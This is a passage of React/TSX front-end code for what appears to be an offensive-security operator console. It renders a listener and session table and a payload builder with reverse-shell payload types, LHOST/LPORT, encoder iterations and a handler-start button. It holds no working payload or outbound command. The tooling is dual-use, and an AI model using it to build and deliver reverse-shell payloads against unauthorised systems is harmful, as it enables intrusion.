                          className={cx(
                            'py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface tabular-nums cursor-pointer',
                            selectedListener?.id === lst.id && 'bg-dark-secondary-container/20',
                          )}
                        >
                          {lst.lport}
                        </td>
                      ))
                    ) : (
                      <td className="py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface-variant">
                        —
                      </td>
                    )}
                  </tr>

                  {/* ExitOnSession */}
                  <tr>
                    <td className="py-2.5 px-3 text-dark-on-surface-variant font-label text-label-sm whitespace-nowrap">
                      ExitOnSession
                    </td>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => (
                        <td
                          key={lst.id}
                          onClick={() => handleSelectListener(lst)}
                          className={cx(
                            'py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface cursor-pointer',
                            selectedListener?.id === lst.id && 'bg-dark-secondary-container/20',
                          )}
                        >
                          {exitOnSessionMap[lst.id] ? 'True' : 'False'}
                        </td>
                      ))
                    ) : (
                      <td className="py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface-variant">
                        —
                      </td>
                    )}
                  </tr>

                  {/* Sessions */}
                  <tr>
                    <td className="py-2.5 px-3 text-dark-on-surface-variant font-label text-label-sm whitespace-nowrap">
                      Sessions
                    </td>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => (
                        <td
                          key={lst.id}
                          onClick={() => handleSelectListener(lst)}
                          className={cx(
                            'py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface tabular-nums cursor-pointer',
                            selectedListener?.id === lst.id && 'bg-dark-secondary-container/20',
                          )}
                        >
                          {lst.sessionsCount} active
                        </td>
                      ))
                    ) : (
                      <td className="py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface-variant">
                        —
                      </td>
                    )}
                  </tr>

                  {/* Status */}
                  <tr>
                    <td className="py-2.5 px-3 text-dark-on-surface-variant font-label text-label-sm whitespace-nowrap">
                      Status
                    </td>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => (
                        <td
                          key={lst.id}
                          onClick={() => handleSelectListener(lst)}
                          className={cx(
                            'py-2.5 px-3 cursor-pointer',
                            selectedListener?.id === lst.id && 'bg-dark-secondary-container/20',
                          )}
                        >
                          <StatusPill
                            tone={lst.status === 'Listening' ? 'success' : 'warning'}
                          >
                            {lst.status === 'Listening' ? 'RUNNING' : 'PAUSED'}
                          </StatusPill>
                        </td>
                      ))
                    ) : (
                      <td className="py-2.5 px-3">
                        <StatusPill tone="neutral">IDLE</StatusPill>
                      </td>
                    )}
                  </tr>

                  {/* Actions */}
                  <tr>
                    <td className="py-2.5 px-3 text-dark-on-surface-variant font-label text-label-sm whitespace-nowrap">
                      Actions
                    </td>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => (
                        <td
                          key={lst.id}
                          className={cx(
                            'py-2.5 px-3 whitespace-nowrap',
                            selectedListener?.id === lst.id && 'bg-dark-secondary-container/20',
                          )}
                        >
                          <div className="flex items-center gap-1.5">
                            <button
                              type="button"
                              onClick={() => void handleToggleListener(lst)}
                              className="inline-flex items-center gap-1 px-2 py-1 rounded bg-dark-surface-container border border-dark-outline-variant font-label text-[11px] text-dark-on-surface hover:border-dark-primary cursor-pointer"
                            >
                              {lst.status === 'Listening' ? (
                                <>
                                  <Square
                                    className="w-2.5 h-2.5 fill-dark-error text-dark-error"
                                    aria-hidden="true"
                                  />
                                  <span>Stop</span>
                                </>
                              ) : (
                                <>
                                  <Play
                                    className="w-2.5 h-2.5 fill-success text-success"
                                    aria-hidden="true"
                                  />
                                  <span>Start</span>
                                </>
                              )}
                            </button>
                            <button
                              type="button"
                              onClick={() => void handleRestartListener(lst)}
                              className="inline-flex items-center gap-1 px-2 py-1 rounded bg-dark-surface-container border border-dark-outline-variant font-label text-[11px] text-dark-on-surface hover:border-dark-primary cursor-pointer"
                            >
                              <RotateCw className="w-3 h-3 text-dark-on-surface-variant" aria-hidden="true" />
                              <span>Restart</span>
                            </button>
                            <Link
                              href="/sessions"
                              className="inline-flex items-center gap-1 px-2 py-1 rounded bg-dark-surface-container border border-dark-outline-variant font-label text-[11px] text-dark-on-surface hover:border-dark-primary"
                            >
                              <ArrowUpRight className="w-3 h-3 text-dark-primary" aria-hidden="true" />
                              <span>Jump to Session</span>
                            </Link>
                          </div>
                        </td>
                      ))
                    ) : (
                      <td className="py-2.5 px-3 text-body-sm text-dark-on-surface-variant">
                        Use <span className="text-dark-primary font-medium">+ Start New Listener</span> or{' '}
                        <span className="text-dark-primary font-medium">Payload Builder</span> to configure a handler.
                      </td>
                    )}
                  </tr>
                </tbody>
              </table>
            </div>
          </Panel>
        </div>

        {/* Right: Payload Builder & Option Inspector */}
        <aside className="col-span-12 xl:col-span-4 flex flex-col gap-gutter-md min-w-0">
          <Panel
            title="Payload Builder & Option Inspector"
            className="flex-1"
            bodyClassName="flex flex-col gap-gutter-sm flex-1 justify-between"
          >
            <div className="flex flex-col gap-gutter-sm">
              {/* Row 1: Platform / Architecture / Type */}
              <div className="grid grid-cols-12 gap-gutter-xs">
                <label className="col-span-4 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    Platform
                  </span>
                  <div className="relative flex items-center">
                    <Monitor
                      className="w-3.5 h-3.5 text-dark-primary absolute left-2 pointer-events-none"
                      aria-hidden="true"
                    />
                    <select
                      value={platform}
                      onChange={(e) => handlePlatformChange(e.target.value as PayloadPlatform)}
                      className="w-full rounded bg-dark-surface-container border border-dark-outline-variant pl-7 pr-2 py-1.5 font-body text-body-sm text-dark-on-surface focus:border-dark-primary outline-none"
                    >
                      <option value="Windows">Windows</option>
                      <option value="Linux">Linux</option>
                      <option value="PHP">PHP</option>
                      <option value="Multi">Multi</option>
                    </select>
                  </div>
                </label>

                <label className="col-span-3 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    Architecture
                  </span>
                  <select
                    value={arch}
                    onChange={(e) => handleArchChange(e.target.value as PayloadArch)}
                    className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2 py-1.5 font-mono text-mono-sm text-dark-on-surface focus:border-dark-primary outline-none"
                  >
                    <option value="x64">x64</option>
                    <option value="x86">x86</option>
                    <option value="php">php</option>
                    <option value="cmd">cmd</option>
                  </select>
                </label>

                <label className="col-span-5 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    Type
                  </span>
                  <select
                    value={payloadType}
                    onChange={(e) => handleTypeChange(e.target.value as PayloadType)}
                    className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2 py-1.5 font-body text-body-sm text-dark-on-surface focus:border-dark-primary outline-none"
                  >
                    <option value="Reverse TCP (Staged)">Reverse TCP (Staged)</option>
                    <option value="Reverse HTTPS (Staged)">Reverse HTTPS (Staged)</option>
                    <option value="Reverse HTTP (Staged)">Reverse HTTP (Staged)</option>
                    <option value="Reverse TCP (Stageless)">Reverse TCP (Stageless)</option>
                    <option value="Bind TCP">Bind TCP</option>
                  </select>
                </label>
              </div>

              {/* Row 2: Selected Payload */}
              <label className="flex flex-col gap-1">
                <span className="font-label text-label-sm text-dark-on-surface-variant">
                  Selected Payload
                </span>
                <select
                  value={selectedPayload}
                  onChange={(e) => {
                    setSelectedPayload(e.target.value);
                    const matched = PAYLOAD_TEMPLATES.find((t) => t.payload === e.target.value);
                    if (matched) {
                      setPlatform(matched.platform);
                      setArch(matched.arch);
                      setPayloadType(matched.type);
                      setFormat(matched.defaultFormat);
                    }
                  }}
                  className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2.5 py-1.5 font-mono text-mono-sm text-dark-on-surface focus:border-dark-primary outline-none"
                >
                  {matchingPayloads.map((tpl) => (
                    <option key={tpl.payload} value={tpl.payload}>
                      {tpl.payload}
                    </option>
                  ))}
                  {!matchingPayloads.some((t) => t.payload === selectedPayload) && (
                    <option value={selectedPayload}>{selectedPayload}</option>
                  )}
                </select>
              </label>

              {/* Row 3: LHOST / LPORT / EXITFUNC */}
              <div className="grid grid-cols-12 gap-gutter-xs">
                <label className="col-span-5 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    LHOST
                  </span>
                  <input
                    type="text"
                    list="nexus-lhost-options"
                    placeholder="Bind IP"
                    value={builderLhost}
                    onChange={(e) => setBuilderLhost(e.target.value)}
                    className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2 py-1.5 font-mono text-mono-sm text-dark-on-surface placeholder:text-dark-on-surface-variant focus:border-dark-primary outline-none"
                  />
                  <datalist id="nexus-lhost-options">
                    {boundInterfaces.map((ip) => (
                      <option key={ip} value={ip} />
                    ))}
                  </datalist>
                </label>

                <label className="col-span-3 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    LPORT
                  </span>
                  <input
                    type="number"
                    min={1}
                    max={65535}
                    value={builderLport}
                    onChange={(e) => setBuilderLport(e.target.value)}
                    className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2 py-1.5 font-mono text-mono-sm text-dark-on-surface tabular-nums focus:border-dark-primary outline-none"
                  />
                </label>

                <label className="col-span-4 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    EXITFUNC
                  </span>
                  <select
                    value={exitFunc}
                    onChange={(e) =>
                      setExitFunc(e.target.value as (typeof EXITFUNC_OPTIONS)[number])
                    }
                    className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2 py-1.5 font-mono text-mono-sm text-dark-on-surface focus:border-dark-primary outline-none"
                  >
                    {EXITFUNC_OPTIONS.map((opt) => (
                      <option key={opt} value={opt}>
                        {opt}
                      </option>
                    ))}
                  </select>
                </label>
              </div>

              {/* Row 4: Encoder / Iterations / Format */}
              <div className="grid grid-cols-12 gap-gutter-xs items-start">
                <label className="col-span-5 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    Encoder
                  </span>
                  <select
                    value={encoder}
                    onChange={(e) => setEncoder(e.target.value)}
                    className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2 py-1.5 font-mono text-mono-sm text-dark-on-surface focus:border-dark-primary outline-none"
                  >
                    {ENCODER_OPTIONS.map((opt) => (
                      <option key={opt.value} value={opt.value}>
                        {opt.label}
                      </option>
                    ))}
                  </select>
                  <span className="font-body text-[11px] text-dark-on-surface-variant">
                    (or none)
                  </span>
                </label>

                <label className="col-span-3 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    Iterations
                  </span>
                  <input
                    type="number"
                    min={0}
                    max={20}
                    disabled={encoder === 'none'}
                    value={encoder === 'none' ? '0' : iterations}
                    onChange={(e) => setIterations(e.target.value)}
                    className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2 py-1.5 font-mono text-mono-sm text-dark-on-surface tabular-nums focus:border-dark-primary outline-none disabled:opacity-50"
                  />
                </label>

                <label className="col-span-4 flex flex-col gap-1 min-w-0">
                  <span className="font-label text-label-sm text-dark-on-surface-variant">
                    Format
                  </span>
                  <select
                    value={format}
                    onChange={(e) => setFormat(e.target.value as PayloadFormat)}
                    className="w-full rounded bg-dark-surface-container border border-dark-outline-variant px-2 py-1.5 font-body text-body-sm text-dark-on-surface focus:border-dark-primary outline-none"
                  >
                    {(Object.keys(FORMAT_META) as PayloadFormat[]).map((key) => (
                      <option key={key} value={key}>
                        {FORMAT_META[key].label}
                      </option>
                    ))}
                  </select>
                </label>
              </div>

              {/* Safe Mode Notice */}
              <div
                className={cx(
                  'rounded border px-gutter-sm py-1.5 flex items-center gap-2 font-body text-body-sm',
                  safeMode
                    ? 'bg-warning-container/40 border-warning/40 text-on-warning-container'
                    : 'bg-dark-surface-container border-dark-outline-variant text-dark-on-surface-variant',
                )}
              >
                {safeMode ? (
                  <>
                    <AlertTriangle className="w-4 h-4 text-warning shrink-0" aria-hidden="true" />
                    <span>Safe Mode: Rate-limits applied. Verifying output payload integrity.</span>
                  </>
                ) : (
                  <>
                    <ShieldCheck className="w-4 h-4 text-dark-primary shrink-0" aria-hidden="true" />
                    <span>Standard Mode: Verify LHOST/LPORT options before starting handler.</span>
                  </>
                )}
              </div>

              {builderMessage && (
                <div
                  role="status"
                  className="rounded border border-warning/40 bg-warning-container/30 px-gutter-sm py-1.5 font-body text-body-sm text-on-warning-container"
                >
                  {builderMessage}
                </div>
              )}

              {/* Artifact Preview & SHA-256 Hash */}
              <div className="rounded bg-dark-surface-container border border-dark-outline-variant p-gutter-sm flex flex-col gap-2">
                <div className="flex items-center justify-between gap-2">
                  <span className="font-headline text-title-sm text-dark-on-surface">
                    Artifact Preview &amp; SHA-256 Hash
                  </span>
                  {activeArtifact && (
                    <button
                      type="button"
                      onClick={() => handleDownloadArtifact(activeArtifact)}
                      className="inline-flex items-center gap-1 font-label text-label-sm text-dark-primary hover:underline cursor-pointer"
                    >
                      <Download className="w-3 h-3" aria-hidden="true" />
                      <span>Download .rc</span>
                    </button>
                  )}
                </div>

                <div className="flex flex-col gap-1">
                  <span className="font-label text-[11px] text-dark-on-surface-variant">
                    Filename
                  </span>
                  <div className="rounded bg-dark-surface-container-lowest border border-dark-outline-variant px-2.5 py-1.5 flex items-center justify-between gap-2 font-mono text-mono-sm">
                    <span className="text-dark-on-surface truncate">
                      {activeArtifact ? activeArtifact.filename : previewFilename}
                    </span>
                    <span className="text-dark-on-surface-variant tabular-nums shrink-0">
                      {activeArtifact ? `${activeArtifact.sizeBytes} B` : 'Not staged'}
                    </span>
                  </div>
                </div>

                <div className="flex flex-col gap-1">
                  <span className="font-label text-[11px] text-dark-on-surface-variant">
                    SHA-256
                  </span>
                  <div className="rounded bg-dark-surface-container-lowest border border-dark-outline-variant px-2.5 py-1.5 flex items-center justify-between gap-2 font-mono text-mono-sm">
                    <span className="text-dark-on-surface truncate tabular-nums">
                      {activeArtifact
                        ? activeArtifact.sha256
                        : 'Generate artifact to compute SHA-256'}
                    </span>
                    <button
                      type="button"
                      onClick={() => void handleCopySha256()}
                      disabled={!activeArtifact}
                      aria-label="Copy SHA-256 digest"
                      title="Copy SHA-256 digest"
                      className="text-dark-on-surface-variant hover:text-dark-primary disabled:opacity-40 cursor-pointer disabled:cursor-not-allowed shrink-0"
                    >
                      {copiedHash ? (
                        <Check className="w-3.5 h-3.5 text-success" aria-hidden="true" />
                      ) : (
                        <Copy className="w-3.5 h-3.5" aria-hidden="true" />
                      )}
                    </button>
                  </div>
                </div>
              </div>
            </div>

            {/* Action Buttons */}
            <div className="grid grid-cols-2 gap-gutter-sm pt-gutter-xs">
              <ToolButton
                variant="primary"
                icon={<Play className="w-3.5 h-3.5 fill-current" aria-hidden="true" />}
                onClick={handleStartFromBuilder}
                disabled={submittingHandler}
                className="justify-center"
              >
                {submittingHandler ? 'Starting…' : 'Start Handler'}
              </ToolButton>
              <ToolButton
                icon={<Hammer className="w-3.5 h-3.5" aria-hidden="true" />}
                onClick={() => void handleGenerateArtifact()}
                className="justify-center"
              >
                Generate Artifact
              </ToolButton>
            </div>
          </Panel>
        </aside>
      </div>
    </main>
  );
}
